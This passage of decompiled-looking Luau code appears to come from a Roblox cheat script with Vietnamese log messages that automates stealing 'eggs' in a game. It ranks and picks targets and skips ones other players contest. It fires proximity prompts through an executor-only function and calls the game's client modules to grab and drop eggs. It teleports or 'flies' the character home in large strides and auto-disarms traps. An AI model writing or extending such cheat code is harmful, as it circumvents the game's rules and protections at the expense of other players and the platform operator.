				v5 = v2
				v6 = flag
				flag2 = v4 < 200
			else
				v4 = magnitude
				v5 = v2
				v6 = flag
				flag2 = flag3
			end
		else
			v4 = magnitude
			v5 = v2
			v6 = flag
			flag2 = recoverDropped
		end
	else
		v4 = magnitude
		v5 = v2
		v6 = flag
		flag2 = v3
	end

	local v7

	if v5 then
		v7 = flag2
	else
		if not v6 then
			return nil
		end
		v7 = flag2
	end

	if not tbl10.Safe(arg) then
		return nil
	end

	local n, n2

	if tbl.StealMissingIndex then
		if tbl10.Index[arg.Category] then
			if v5 then
				if v7 then
					n = 3
				else
					n = 2
				end
			else
				n2 = 0

				if v7 then
					n = 3
				else
					n = n2
				end
			end
		elseif v5 then
			if v7 then
				n = 3
			else
				n = 2
			end
		else
			n2 = 1

			if v7 then
				n = 3
			else
				n = n2
			end
		end
	elseif v5 then
		if v7 then
			n = 3
		else
			n = 2
		end
	else
		n2 = 0

		if v7 then
			n = 3
		else
			n = n2
		end
	end

	if tbl11.Priority == arg.Uid then
		local priorityAt = tbl11.PriorityAt

		if os.clock() - priorityAt < 12 then
			n = 4
		end
	end

	return { Entry = arg, Tier = n, Score = tbl10.Score(arg, arg2, v4), Dist = v4, Boosted = v5 }
end

tbl10.Ranked = function(arg, arg2)
	local tbl26 = {}

	for _, v in ipairs(tbl10.Records()) do
		local v2 = tbl10.Candidate(v, arg, arg2)

		if v2 then
			table.insert(tbl26, v2)
		end
	end

	table.sort(tbl26, function(arg3, arg4)
		if arg3.Tier == arg4.Tier then
			return arg3.Score > arg4.Score
		end
		return arg3.Tier > arg4.Tier
	end)

	return tbl26
end

tbl10.Contested = function(arg, arg2)
	local localPlayer = Players.LocalPlayer
	local v = tbl10.Where(arg)
	local v2, v3, v4 = ipairs(Players:GetPlayers())

	for _, v7 in v2, v3, v4 do
		local flag = v7 ~= localPlayer
		local character, v8, v9, v10, v11

		if flag then
			character = v7.Character
		else
			character = flag
		end

		character = character and character:FindFirstChild("HumanoidRootPart")
		character = character and (character.Position - v).Magnitude

		if character then
			if character < 14 then
				if character < arg2 then
					return v7
				end

				continue
			end

			continue
		end
	end

	return nil
end

tbl10.CampSpot = function()
	local v = ipairs
	local stealAreas

	if type(tbl.StealAreas) == "table" then
		stealAreas = tbl.StealAreas or {}
	else
		stealAreas = {}
	end

	local v2, v3, v4 = v(stealAreas)
	local v5 = nil

	for _, v8 in v2, v3, v4 do
		if tbl10.Nests[v8] then
			if v5 then
				local v9 = tbl10.Best[v8]
				local n3, v10, v11, v12, v13

				if v9 then
					n3 = v9
				else
					n3 = 0
				end

				local v14 = tbl10.Best[v5]
				local n4, v15, v16, v17, v18

				if v14 then
					n4 = v14
				else
					n4 = 0
				end

				if n3 > n4 then
					v5 = v8
				end
			else
				v5 = v8
			end
		end
	end

	if not v5 then
		local v8, v9, v10 = pairs(tbl10.Best)

		for k, v13 in v8, v9, v10 do
			if tbl10.Nests[k] then
				if v5 then
					local v14 = tbl10.Best[v5]
					local n5, v15, v16, v17, v18

					if v14 then
						n5 = v14
					else
						n5 = 0
					end

					if v13 > n5 then
						v5 = k
					end
				else
					v5 = k
				end
			end
		end
	end

	local v8 = v5 and tbl10.Nests[v5]

	if not v8 then
		return nil
	end

	local v9, v10, v11 = pairs(v8)
	local vector = Vector3.zero
	local n3 = 0

	for _, v12 in v9, v10, v11 do
		vector += v12
		n3 += 1
	end

	if n3 == 0 then
		return nil
	end
	return vector / n3, v5
end

tbl11.Sync = function(uid)
	if uid ~= nil == tbl11.Carrying then
		tbl11.DoubtAt = nil
		return
	end
	local carryAt = tbl11.CarryAt
	if os.clock() - carryAt < 3 then
		return
	end
	local lastDelivered = tbl11.LastDelivered
	if os.clock() - lastDelivered < 5 then
		return
	end
	tbl11.DoubtAt = tbl11.DoubtAt or os.clock()
	local doubtAt = tbl11.DoubtAt
	if os.clock() - doubtAt < 3 then
		return
	end
	tbl11.DoubtAt = nil
	tbl11.Carrying = uid ~= nil
	tbl11.Uid = uid
	tbl2.Log("WARN", "Carry state resynced: " .. tostring(uid))
end

tbl11.Active = function()
	return tbl.AutoSteal or tbl11.Boosted == true
end

tbl11.Holding = function(arg)
	return tbl11.Carrying and tbl11.Uid == arg
end

tbl11.Delivered = function(arg)
	return tbl11.LastDelivered >= arg
end

tbl11.Knock = function()
	local num = tonumber(Players.LocalPlayer:GetAttribute("RagdollEndTime"))
	if num then
		return math.max(num - Workspace:GetServerTimeNow(), 0)
	end
	return 0
end

tbl11.OnCarry = function(arg)
	if type(arg) == "table" then
		tbl11.Carrying = arg.IsCarrying == true
		local v = tbl11
		local uid

		if tbl11.Carrying then
			uid = tostring(arg.Uid) or nil
		else
			uid = nil
		end

		v.Uid = uid
		tbl11.DoubtAt = nil

		if not tbl11.Carrying then
			return
		end

		local v2 = tbl10.ByUid[tbl11.Uid]
		tbl11.CarryAt = os.clock()
		tbl11.Mult = tonumber(arg.SpeedMultiplier) or tbl11.Mult
		local v3 = tbl11
		local v4 = v2
		local v5, rate

		if v4 then
			v5 = v3
			rate = v4.Rate or 0
		else
			v5 = v3
			rate = 0
			v5.CarryRate = rate
			return
		end

		v5.CarryRate = rate
		return
	end
end

tbl11.OnVerdict = function(arg)
	local uid = tbl11.Uid
	local v = uid and tbl10.ByUid[uid]
	tbl11.LastDelivered = os.clock()
	local v2 = tbl11
	v2.Gained = v2.Gained + (tbl11.CarryRate or 0)
	tbl11.Carrying = false
	tbl11.Uid = nil
	tbl2.Count("Delivered")
	local v3

	if uid then
		tbl11.Fails[uid] = nil
		v3 = v
	else
		v3 = v
	end

	local log = tbl2.Log
	local v4, v5, category, v6

	if v3 then
		local v7 = v3
		v4 = log
		v5 = v7
		category = v5.Category

		if not category then
			local v8 = v4
			v3 = v5
			log = v8
			v6 = v3
			v4 = log
			v5 = v6
			category = "egg"
		end
	else
		v6 = v3
		v4 = log
		v5 = v6
		category = "egg"
	end

	v4("OK", "Delivered " .. category .. " +" .. tbl4.Format(tbl11.CarryRate or 0) .. "/s")
	if type(tbl23.Delivered) == "function" then
		task.spawn(pcall, tbl23.Delivered, arg, v5)
		return
	end
end

tbl11.OnShifted = function(arg)
	if type(arg) == "table" then
		if arg.Uid == nil then
			return
		end
		local str = tostring(arg.Uid)
		tbl11.EggStates[str] = { State = arg.State, At = os.clock() }
		if typeof(arg.BoundsCFrame) ~= "CFrame" then
			return
		end

		tbl11.EggSpots[str] = arg.BoundsCFrame.Position
		return
	end
end

tbl11.OnBatch = function(arg)
	if type(arg) == "table" then
		local v = pairs
		local records = arg.Records or arg

		for _, record in v(records) do
			tbl11.OnShifted(record)
		end

		return
	end
end

tbl11.OnGone = function(arg)
	local uid

	if type(arg) == "table" then
		uid = arg.Uid or arg
	else
		uid = arg
	end

	if uid == nil then
		return
	end
	tbl11.EggStates[tostring(uid)] = { State = "Gone", At = os.clock() }
end

tbl11.OnAlert = function(arg)
	if type(arg) == "table" then
		if type(arg.Text) ~= "string" then
			return
		end

		tbl11.Alert = arg.Text
		if not arg.Text:find("Delivery failed", 1, true) then
			return
		end

		tbl11.LastFailed = os.clock()
		return
	end
end

tbl11.OnSpawn = function(arg)
	tbl11.Carrying = false
	tbl11.Uid = nil
	tbl11.Straight = false
	tbl11.Crossing = false

	tbl2.Connect(arg:GetAttributeChangedSignal("IsTrapped"), function()
		if tbl.AntiTrap then
			if arg:GetAttribute("IsTrapped") ~= true then
				return
			end

			tbl11.Free()
			return
		end
	end)
end

tbl11.Start = function()
	if tbl11.Started then
		return
	end
	tbl11.Started = true
	tbl3.On("RE/EggWorld/FieldEggCarry", tbl11.OnCarry)
	tbl3.On("RE/EggWorld/FieldEggRedeemVerdict", tbl11.OnVerdict)
	tbl3.On("RE/EggWorld/FieldEggShifted", tbl11.OnShifted)
	tbl3.On("RE/EggWorld/FieldEggBatchShifted", tbl11.OnBatch)
	tbl3.On("RE/EggWorld/FieldEggGone", tbl11.OnGone)
	tbl3.On("RE/Alerts/Raise", tbl11.OnAlert)

	tbl3.On("RE/EggWorld/FieldEggCycleCountdown", function(arg)
		local v = tbl11
		local cycle = {}
		local seconds

		if type(arg) == "table" then
			seconds = arg.Seconds or arg.Remaining or arg.EndsAt or arg
		else
			seconds = arg
		end

		cycle.Value = seconds
		cycle.At = os.clock()
		v.Cycle = cycle
	end)

	tbl3.On("RE/GuardPatrol/SpeedTollOffer", function()
		tbl11.CaughtAt = os.clock()
	end)

	tbl3.On("RE/GuardPatrol/ForestStrike", function()
		tbl11.CaughtAt = os.clock()
	end)

	tbl3.On("RE/Treadmill/SpeedGained", function()
		tbl12.GainAt = os.clock()
	end)

	tbl2.Connect(Players.LocalPlayer.CharacterAdded, tbl11.OnSpawn)

	tbl2.Connect(CollectionService:GetInstanceAddedSignal("PlacedTrap"), function(arg)
		if tbl.AntiTrap then
			task.defer(tbl11.Disarm, arg)
			return
		end
	end)

	local character = Players.LocalPlayer.Character
	if character then
		tbl11.OnSpawn(character)
		return
	end
end

tbl11.Issue = function(arg, arg2)
	local n = (tbl11.Fails[arg.Uid] or 0) + 1
	local flag = n >= 3
	tbl11.Fails[arg.Uid] = n
	local blocked = tbl11.Blocked
	local uid = arg.Uid
	local now = os.clock()
	local v, v2, v3, v4, n2

	if flag then
		v = flag
		v2 = blocked
		v3 = uid
		v4 = now
		n2 = 600
	else
		local v5 = n
		v = flag
		v2 = blocked
		v3 = uid
		v4 = now
		n2 = 8 * v5
	end

	v2[v3] = v4 + n2
	tbl11.LastIssue = string.format("%s (%s): %s", arg.Category, arg.Area, arg2)
	local insert = table.insert
	local issues = tbl11.Issues
	local v5 = os.date("%H:%M ")
	local lastIssue = tbl11.LastIssue
	local v6, v7, v8, v9, str

	if v then
		v6 = insert
		v7 = issues
		v8 = v5
		v9 = lastIssue
		str = " · bỏ qua 10 phút"
	else
		v6 = insert
		v7 = issues
		v8 = v5
		v9 = lastIssue
		str = ""
	end

	v6(v7, 1, v8 .. v9 .. str)

	if #tbl11.Issues > 6 then
		table.remove(tbl11.Issues)
	end

	tbl2.Log("WARN", tbl11.LastIssue)
	tbl2.Say("Lỗi: " .. tbl11.LastIssue)
end

tbl11.Pick = function()
	if tbl11.PickAt then
		local pickAt = tbl11.PickAt
		if os.clock() - pickAt < 0.3 then
			return tbl11.Picked
		end
	end

	tbl11.PickAt = os.clock()
	tbl11.Picked = nil
	local v = tbl6.Root()

	if not v then
		return nil
	end

	if tbl.StopWhenFull and tbl10.Full() then
		return nil
	end

	for _, v2 in ipairs(tbl10.Ranked(v)) do
		if tbl.SkipContested then
			if tbl10.Contested(v2.Entry, v2.Dist) then
				continue
			end
			tbl11.Picked = v2
			return v2
		end

		tbl11.Picked = v2
		return v2
	end

	return nil
end

tbl11.EggAt = function(arg)
	local v = Workspace:FindFirstChild(arg)

	if v and v:IsA("Model") then
		return v:GetPivot().Position
	end

	local areaEggSlotsClient = Workspace:FindFirstChild("AreaEggSlotsClient")
	areaEggSlotsClient = areaEggSlotsClient and areaEggSlotsClient:FindFirstChild(arg)

	if areaEggSlotsClient and areaEggSlotsClient:IsA("Model") then
		return areaEggSlotsClient:GetPivot().Position
	end

	local v2 = tbl10.ByUid[arg]
	return tbl11.EggSpots[arg] or v2 and v2.Pos
end

tbl11.Ask = function(arg, arg2)
	task.spawn(function()
		local EggState = tbl4.Require("Client.EggState")

		if EggState then
			local AreaEggSlotIdentity = tbl4.Require("Shared.Util.AreaEggSlotIdentity")
			local v = nil

			pcall(function()
				if
					arg2
					and arg2.State == "Slot"
					and AreaEggSlotIdentity
					and AreaEggSlotIdentity.LooksLikeFirstAreaUid(arg)
				then
					v = AreaEggSlotIdentity.SlotKey(arg2.AreaId, arg2.NestId)
				end
			end)

			local ok, result, result2 = pcall(EggState.CarryFieldEgg, arg, v)

			if not ok then
				return
			end

			local v2 = result2
			if result ~= false then
				return
			end

			tbl11.GrabNote = tostring(v2)
			return
		end
	end)
end

tbl11.Prompt = function(arg)
	if fireproximityprompt then
		local v, v2, v3 = ipairs(Workspace:GetChildren())
		local n = 5
		local v4 = nil

		for _, v7 in v, v2, v3 do
			local flag = v7.Name == "SmartPromptPart"
			local isBasePart, v8, v9, v10, v11

			if flag then
				isBasePart = v7:IsA("BasePart")
			else
				isBasePart = flag
			end

			isBasePart = isBasePart and v7:FindFirstChild("CarryAreaEgg")
			local isProximityPrompt, v12, v13, v14, v15

			if isBasePart then
				isProximityPrompt = isBasePart:IsA("ProximityPrompt")
			else
				isProximityPrompt = isBasePart
			end

			isProximityPrompt = isProximityPrompt and (v7.Position - arg).Magnitude

			if isProximityPrompt and isProximityPrompt < n then
				n = isProximityPrompt
				v4 = isBasePart
			end
		end

		local v7 = v4
		if not v7 then
			return
		end

		pcall(fireproximityprompt, v7)
		return
	end
end

tbl11.Grab = function(arg, arg2)
	local now = os.clock()
	local n = 0
	tbl11.GrabNote = nil

	while os.clock() - now < arg2 do
		if tbl11.Holding(arg.Uid) then
			return true
		end

		if not tbl11.Active() then
			return false
		end

		local v = tbl10.State(arg)
		if v == "Claimed" then
			tbl11.GrabNote = "trứng đã mất"
			return false
		end

		if v == "Gone" then
			tbl11.GrabNote = "trứng đã mất"
			return false
		end

		if v == "GuardCarried" then
			tbl11.GrabNote = "trứng đã mất"
			return false
		end
		local v2 = tbl10.Where(arg)
		local v3 = tbl6.Root()

		if v3 and (v3.Position - v2).Magnitude > 5 then
			local face = tbl7.Face
			tbl7.HoldAt(CFrame.new(v2 + Vector3.new(0, 3, 0)) * face, 0.05)
		end

		if os.clock() - n > 0.3 then
			local v4 = v2
			local now2 = os.clock()
			tbl11.Ask(arg.Uid, arg.Record)

			if os.clock() - now > 0.6 then
				tbl11.Prompt(v4)
				n = now2
			else
				n = now2
			end
		end

		task.wait(0.1)
		continue
	end

	return tbl11.Holding(arg.Uid)
end

tbl11.Regrab = function(arg)
	local now = os.clock()
	local n = 0

	while true do
		if tbl11.Carrying then
			return tbl11.Holding(arg)
		else
			if not (os.clock() - now < 8) then
				return tbl11.Holding(arg)
			end

			if tbl11.Active() then
				local v = tbl11.EggStates[arg]

				if v and v.At >= tbl11.CarryAt and v.State ~= "Dropped" and v.State ~= "Carried" then
					return false
				end

				local v2 = tbl11.EggAt(arg)
				local v3 = tbl6.Root()

				if not v2 then
					return false
				end

				if not v3 then
					return false
				end

				if tbl11.Knock() > 0 then
					tbl2.Say(string.format("Bị hạ gục, chờ %.1fs", tbl11.Knock()))
					task.wait(0.1)
					continue
				end

				if (v3.Position - v2).Magnitude > 40 and not tbl11.Hopping then
					tbl7.GoTo(v2, tbl6.WalkSpeed() * 1.2, { Slack = 4, Budget = 8 })
					continue
				end
				local face = tbl7.Face

				if not tbl7.HoldAt(CFrame.new(v2 + Vector3.new(0, 3, 0)) * face, 0.05) then
					return false
				end

				if os.clock() - n > 0.1 then
					n = os.clock()
					tbl11.Ask(arg, nil)
				end

				continue
			end

			break
		end
	end

	return false
end

tbl11.Drop = function()
	local v = tbl6.Ping()
	task.wait(0.19 + v)

	if not tbl11.Carrying then
		return "lost"
	end

	local EggState = tbl4.Require("Client.EggState")

	if not EggState then
		return "held"
	end

	task.spawn(pcall, EggState.DropFieldEgg, "PlayerRequest")
	local now = os.clock()

	while tbl11.Carrying do
		if os.clock() - now < 1 + v * 2 then
			task.wait()
			continue
		end
		break
	end

	local str

	if tbl11.Carrying then
		str = "held"
	else
		str = "dropped"
	end

	return str
end

tbl11.MidDrop = function(arg, arg2)
	local face = tbl7.Face
	tbl7.HoldAt(CFrame.new(arg2) * face, 0.05)
	local v = tbl11.Drop()
	if v == "lost" then
		return false
	end

	if v == "dropped" and not tbl11.Regrab(arg) then
		return false
	end

	task.wait(0.1)
	return true
end

tbl11.WaitVerdict = function(arg, arg2)
	local now = os.clock()

	while os.clock() - now < arg2 do
		if tbl11.Delivered(arg) then
			return true
		end

		if tbl11.LastFailed >= arg then
			return false
		end
		task.wait(0.1)
	end

	return tbl11.Delivered(arg)
end

tbl11.Cross = function(arg, arg2)
	tbl2.Say("Đang bước qua vạch")
	local now = os.clock()
	local v

	if tbl11.Crossing then
		v = tbl7.Walk(arg2, 6)
	else
		v = tbl7.GoTo(arg2, tbl6.WalkSpeed(), {
			Slack = 2.5,
			Budget = 6,
			Abort = function()
				return tbl11.Delivered(arg) or not tbl11.Carrying
			end,
		})
	end

	if tbl11.WaitVerdict(arg, 2) then
		return true
	end
	local v2 = tbl6.Root()
	local n

	if v2 then
		local x = v2.Position.X
		n = tbl7.Line() - x
	else
		n = 0
	end

	local log = tbl2.Log
	local format = string.format
	local str = tostring(v)
	local n2 = os.clock() - now
	local v3 = tbl6.WalkSpeed()
	local v4, v5, v6, v7, v8, v9, str2

	if n > 0 then
		v4 = n
		v5 = log
		v6 = format
		v7 = str
		v8 = n2
		v9 = v3
		str2 = "đã qua"
	else
		v4 = n
		v5 = log
		v6 = format
		v7 = str
		v8 = n2
		v9 = v3
		str2 = "còn cách"
	end

	local n3 = math.abs(v4)
	local v10, v11, v12, v13, v14, v15, v16, str3

	if tbl11.Carrying then
		v10 = v5
		v11 = v6
		v12 = v7
		v13 = v8
		v14 = v9
		v15 = str2
		v16 = n3
		str3 = "còn cầm"
	else
		v10 = v5
		v11 = v6
		v12 = v7
		v13 = v8
		v14 = v9
		v15 = str2
		v16 = n3
		str3 = "mất trứng"
	end

	v10(
		"WARN",
		v11("Qua vạch hụt: %s sau %.1fs, tốc độ %d, %s vạch %.0f st, %s", v12, v13, v14, v15, v16, str3)
	)
	return false
end

tbl11.WalkHome = function(arg, arg2)
	tbl2.Say("Đang đi bộ qua vạch")

	tbl7.GoTo(tbl7.Home(arg2), tbl6.WalkSpeed(), {
		Slack = 3,
		Budget = math.max((tbl11.Ends or 0) - os.clock(), 4),
		Abort = function()
			local flag = tbl11.Delivered(arg)

			if not flag then
				local carrying = tbl11.Carrying
				local flag2 = not carrying

				if carrying then
					flag = not tbl11.Active()
				else
					flag = flag2
				end
			end

			return flag
		end,
	})

	return tbl11.WaitVerdict(arg, 2)
end

tbl11.AtLine = function(arg, arg2, arg3, arg4)
	local face = tbl7.Face
	tbl7.HoldAt(CFrame.new(arg3) * face, 0.3)
	tbl11.Crossing = true
	tbl7.Restore()
	task.wait(0.15)
	local n = 5
	local n2 = 1

	local n4 = 0 + n2
	local exitTo = nil

	while true do
		local v = tbl11.Drop()

		if v == "lost" then
			exitTo = 1
			break
		else
			local v2 = n
			local v3 = n2

			local v5 = n4
			local v6 = v2
			local v7 = v3

			if v == "dropped" then
				exitTo = 2
				break
			else
				local v9 = v5
				n = v6
				n2 = v7

				local face2 = tbl7.Face
				tbl7.HoldAt(CFrame.new(arg3) * face2, 0.1)
				if v9 + n2 <= n then
					n4 = v9 + n2
					continue
				end
			end

			break
		end
	end

	if exitTo == 1 then
		return tbl11.Delivered(arg2)
	end

	if exitTo == 2 then
		tbl2.Say("Đang nhặt lại trứng ở vạch")
		if not tbl11.Regrab(arg) then
			return tbl11.Delivered(arg2)
		end
	else
		tbl2.Log("WARN", "Không thả được trứng ở vạch, vẫn thử giao")
	end

	local v = tbl7.Home(arg4)
	local n5 = 3
	local n6 = 1

	local n8 = 0 + n6

	while true do
		local now = os.clock()
		local ends = tbl11.Ends
		local v2, huge, v3, v4, v5, v6

		if ends then
			local v7 = n8
			local v8 = n5
			local v9 = n6

			v2 = now
			huge = ends
			v3 = v7
			v4 = v8
			v5 = v9
		else
			local v7 = n8
			local v8 = n5
			local v9 = n6

			v2 = now
			huge = math.huge
			v3 = v7
			v4 = v8
			v5 = v9
		end

		if v2 > huge then
			break
		end
		local v7 = v3
		n5 = v4
		n6 = v5

		if tbl11.Carrying and tbl11.Cross(arg2, v) then
			return true
		end

		if tbl11.Delivered(arg2) then
			return true
		end

		if tbl11.LastFailed >= arg2 then
			return false
		end
		local v8 = tbl11.EggStates[arg]

		if not tbl11.Carrying then
			local v9 = v7
			local v10 = n5
			local v11 = n6

			local v13 = v8
			local v14 = v9
			local v15 = v10
			local v16 = v11

			if not v13 then
				break
			end

			if v13.State ~= "Dropped" then
				break
			end
			v7 = v14
			n5 = v15
			n6 = v16
		end

		if not tbl11.Carrying then
			tbl2.Say("Trứng rơi ở vạch, đang nhặt lại")
			if not tbl11.Regrab(arg) then
				break
			end
		end

		if v7 + n6 <= n5 then
			n8 = v7 + n6
			continue
		end
		break
	end

	if tbl11.Delivered(arg2) then
		return true
	end

	if tbl11.Carrying then
		return tbl11.WalkHome(arg2, arg4)
	end
	return false
end

tbl11.CarryHome = function(arg)
	local tripAt = tbl11.TripAt or os.clock()
	local n = 4
	local n2 = 1

	local n4 = 0 + n2

	while true do
		if tbl11.Delivered(tripAt) then
			return true
		else
			if tbl11.LastFailed >= tripAt then
				return false
			end

			if tbl11.Active() then
				local now = os.clock()
				local ends = tbl11.Ends
				local v, huge, v2, v3, v4, v5

				if ends then
					local v6 = n4
					local v7 = n
					local v8 = n2

					v = now
					huge = ends
					v2 = v6
					v3 = v7
					v4 = v8
				else
					local v6 = n4
					local v7 = n
					local v8 = n2

					v = now
					huge = math.huge
					v2 = v6
					v3 = v7
					v4 = v8
				end

				if v > huge then
					return false
				end
				local v6 = v2
				local v7 = v3
				local v8 = v4

				if not tbl11.Carrying then
					if tbl11.WaitVerdict(tripAt, 0.5) then
						return true
					end

					if not tbl.Regrab then
						return false
					end
					tbl2.Say("Trứng rơi, đang nhặt lại")
					if not tbl11.Regrab(arg) then
						return false
					end
				end

				local v10 = tbl6.Root()

				if not v10 then
					return false
				end

				local v11 = v6
				local v12 = v7
				local v13 = v8

				local v15 = v10
				local v16 = v11
				local v17 = v12
				local v18 = v13

				local v20, v21 = tbl7.Line()
				local v22 = tbl7.Lane(v15.Position.Z)
				local vector = Vector3.new(v20 + 48, v21 + 0.5, v22)
				if v15.Position.X - vector.X <= 20 then
					return tbl11.AtLine(arg, tripAt, vector, v22)
				end
				local v23 = v16
				local v24 = v17
				local v25 = v18

				local v27 = v22
				local v28 = vector
				local v29 = v23
				local v30 = v24
				local v31 = v25

				tbl2.Say("Đang mang trứng về")
				local goTo = tbl7.GoTo
				local mult = tbl11.Mult
				local n5 = tbl6.WalkSpeed() * mult * tbl.CarryBoost
				local tbl26 = { Slack = 6 }
				local max = math.max
				local ends2 = tbl11.Ends
				local v33, v34, v35, v36, n6, v37, v38, v39, v40

				if ends2 then
					local v41 = v29
					local v42 = v30
					local v43 = v31

					v33 = goTo
					v34 = n5
					v35 = tbl26
					v36 = max
					n6 = ends2
					v37 = v41
					v38 = v42
					v39 = v43
				else
					local v41 = v29
					local v42 = v30
					local v43 = v31

					v33 = goTo
					v34 = n5
					v35 = tbl26
					v36 = max
					n6 = 0
					v37 = v41
					v38 = v42
					v39 = v43
				end

				v35.Budget = v36(n6 - os.clock(), 1)

				v35.Abort = function()
					local flag = tbl11.Delivered(tripAt)

					if not flag then
						local carrying = tbl11.Carrying
						local flag2 = not carrying

						if carrying then
							flag = not tbl11.Active()
						else
							flag = flag2
						end
					end

					return flag
				end

				local v41 = v33(v28, v34, v35)
				if v41 == "arrived" then
					return tbl11.AtLine(arg, tripAt, v28, v27)
				end
				local v42 = v41
				local v43 = v37
				local v44 = v38
				local v45 = v39

				if v42 == "cancel" then
					return tbl11.Delivered(tripAt)
				end

				if v42 == "dead" then
					return tbl11.Delivered(tripAt)
				end
				local v47 = v43
				n = v44
				n2 = v45

				if not (v47 + n2 <= n) then
					return tbl11.Delivered(tripAt)
				end

				n4 = v47 + n2
				continue
			end

			break
		end
	end

	return false
end

tbl11.Drops = function(arg, arg2, arg3, arg4)
	local n = arg - arg2
	local ceil = math.ceil
	local straightSegment

	if arg4 then
		straightSegment = tbl11.StraightSegment or tbl11.HopSegment
	else
		straightSegment = tbl11.HopSegment
	end

	local v = ceil(n / straightSegment)
	local n2

	if arg4 then
		n2 = v
	else
		n2 = math.max(v, 3)
	end

	local tbl26 = {}
	local n3 = 0
	local n4 = n2 - 1 + 0
	local n5 = 1
	local v2 = n3

	if n3 + n5 <= n4 then
		local n6 = n3 + n5
		local n7 = v2 + n5

		while true do
			table.insert(tbl26, arg - n * n7 / n2)
			local v3 = n6

			if not (n6 + n5 <= n4) then
				break
			end

			n6 += n5
			n7 = v3 + n5
		end
	end

	return tbl26
end

tbl11.HopReturn = function(arg)
	local tripAt = tbl11.TripAt or os.clock()
	local v = tbl6.Root()

	if not v then
		return false
	end

	local fastStealV2 = tbl.FastStealV2 and tbl7.Swap()
	local v2, v3 = tbl7.Line()
	local v4 = tbl7.Lane(v.Position.Z)
	local vector = Vector3.new(v2 + 48, v3 + 0.5, v4)
	local x = v.Position.X
	tbl11.Straight = fastStealV2

	if x - vector.X > 20 then
		local v5 = v
		local v6 = fastStealV2
		local v7 = x
		local hopRatio = tbl11.HopRatio
		local n = math.max(math.max(tbl6.WalkSpeed(), 16) * hopRatio, 40)
		local n2 = v5.Position.Y + 42
		local v8 = tbl7.Path(Vector3.new(v7, n2, v4), Vector3.new(vector.X, n2, v4), n)
		local v9 = tbl11.Drops(v7, vector.X, #v8, v6 == true)
		local n3 = 1

		if
			tbl7.Hop(v8, tbl11.HopGap, function(arg2, arg3)
				if not tbl11.Active() then
					return false
				end

				tbl2.Say(string.format("Đang mang trứng về · X %d", math.floor(arg3.X)))

				if not tbl11.Carrying then
					local target = tbl11.Target

					if target and target.Pos and math.abs(arg3.X - target.Pos.X) < 150 then
						tbl2.Say("Lính canh lấy lại trứng, bỏ qua")
						return false
					end

					if not tbl.Regrab then
						return false
					end
					tbl2.Say("Trứng tuột, đang nhặt lại")
					if not tbl11.Regrab(arg) then
						return false
					end
				end

				if not v9[n3] then
					return true
				end

				if arg3.X > v9[n3] then
					return true
				end
				n3 += 1
				return tbl11.MidDrop(arg, Vector3.new(arg3.X, vector.Y, v4))
			end) ~= "arrived"
		then
			return tbl11.Delivered(tripAt)
		end
	end

	return tbl11.AtLine(arg, tripAt, vector, v4)
end

tbl11.Fast = function()
	local flag = tbl.FastStealV3 == true

	if flag then
		flag = (tbl11.Pulls or 0) < 3
	end

	return flag
end

tbl11.Stride = function()
	return math.clamp(tonumber(tbl.HopStride) or 500, 50, 650)
end

tbl11.CarryStride = function()
	return math.clamp(tonumber(tbl.CarryStride) or 300, 50, 650)
end

tbl11.Fly = function(D, a, j, Y)
	local N, o = os.clock(), Y or tbl11.Stride()
	if not (tbl7.Swapped()) then
		tbl7.Swap()
	end
	while os.clock() - N < a do
		Y = tbl6.Root()
		if Y then
			if not (tbl6.Alive()) then
				return "dead"
			end
		else
			return "dead"
		end
		if not (tbl11.Active()) then
			return "cancel"
		end
		if j and j() then
			return "abort"
		end
		if tbl7.Paused() then
			task.wait(0.05)
		else
			local V = Y.Position
			local M = D - V
			if M.Magnitude < 6 then
				return "arrived"
			end
			tbl7.HoldAt(CFrame.new(V + M.Unit * math.min(M.Magnitude, o)), 0.1)
		end
	end
	return "timeout"
end

tbl11.FlyHome = function(arg)
	local tripAt = tbl11.TripAt or os.clock()
	local v = tbl6.Root()

	if not v then
		return false
	end

	local v2, v3 = tbl7.Line()
	local v4 = tbl7.Lane(v.Position.Z)
	local vector = Vector3.new(v2 + 48, v3 + 0.5, v4)
	local flag = false
	tbl2.Say("Đang bay trứng về")

	local function fn()
		flag = not tbl11.Carrying
		return flag or tbl11.Delivered(tripAt)
	end

	local carryStride = tbl11.CarryStride
	local v5 = tbl11.Fly(tbl7.Home(v4), 20, fn, carryStride())
	if tbl11.Delivered(tripAt) then
		return true
	end
	local v6 = v4
	local v7 = vector
	local v8 = v5

	if flag then
		tbl11.Pulls = (tbl11.Pulls or 0) + 1
		tbl2.Log(
			"WARN",
			string.format("Bay nhanh bị mất trứng (%d/3), bước %d studs", tbl11.Pulls, tbl11.CarryStride())
		)
		return tbl11.CarryHome(arg)
	end

	tbl7.Restore()
	if tbl11.WaitVerdict(tripAt, 2.5) then
		return true
	end

	if v8 ~= "arrived" then
		return tbl11.CarryHome(arg)
	end

	if tbl11.Carrying then
		return tbl11.AtLine(arg, tripAt, v7, v6)
	end
	return tbl11.Delivered(tripAt)
end

tbl11.Return = function(arg)
	if tbl11.Fast() then
		return tbl11.FlyHome(arg)
	end

	if not tbl.HopHome and not tbl.FastStealV2 then
		return tbl11.CarryHome(arg)
	end

	tbl11.Hopping = true
	local flag = tbl7.Shielded(tbl11.HopReturn, arg) == true
	tbl11.Hopping = false
	return flag
end

tbl11.LostReason = function()
	local tripAt = tbl11.TripAt or 0
	if tbl11.CaughtAt >= tripAt then
		return "bị lính bắt"
	end

	if tbl11.LastFailed >= tripAt then
		return "giao thất bại, trứng về tổ"
	end

	if tbl11.Knock() > 0 then
		return "bị đánh rơi trứng"
	end

	if tbl6.Alive() then
		return "mất trứng trên đường về"
	end
	return "nhân vật chết"
end

tbl11.Finish = function(arg)
	tbl11.Returning = true
	tbl11.Ends = os.clock() + 55
	local ok, result = pcall(tbl11.Return, arg.Uid)
	tbl11.Returning = false
	tbl11.Hopping = false
	tbl11.Crossing = false
	tbl11.Straight = false
	tbl11.Ends = nil

	if ok then
		if not result then
			local delivered = tbl11.Delivered
			local tripAt = tbl11.TripAt or 0

			if not delivered(tripAt) then
				if tbl11.Carrying then
					tbl2.Say("Chưa giao được " .. arg.Category .. ", thử lại")
					return
				end
				tbl2.Count("Lost")
				tbl11.Issue(arg, tbl11.LostReason())
				tbl11.TripAt = nil
				return
			end
		end
	else
		tbl2.Log("ERROR", "Return " .. tostring(result))

		if not tbl11.Delivered(tbl11.TripAt or 0) then
			if tbl11.Carrying then
				tbl2.Say("Chưa giao được " .. arg.Category .. ", thử lại")
				return
			end
			tbl2.Count("Lost")
			tbl11.Issue(arg, tbl11.LostReason())
			tbl11.TripAt = nil
			return
		end
	end

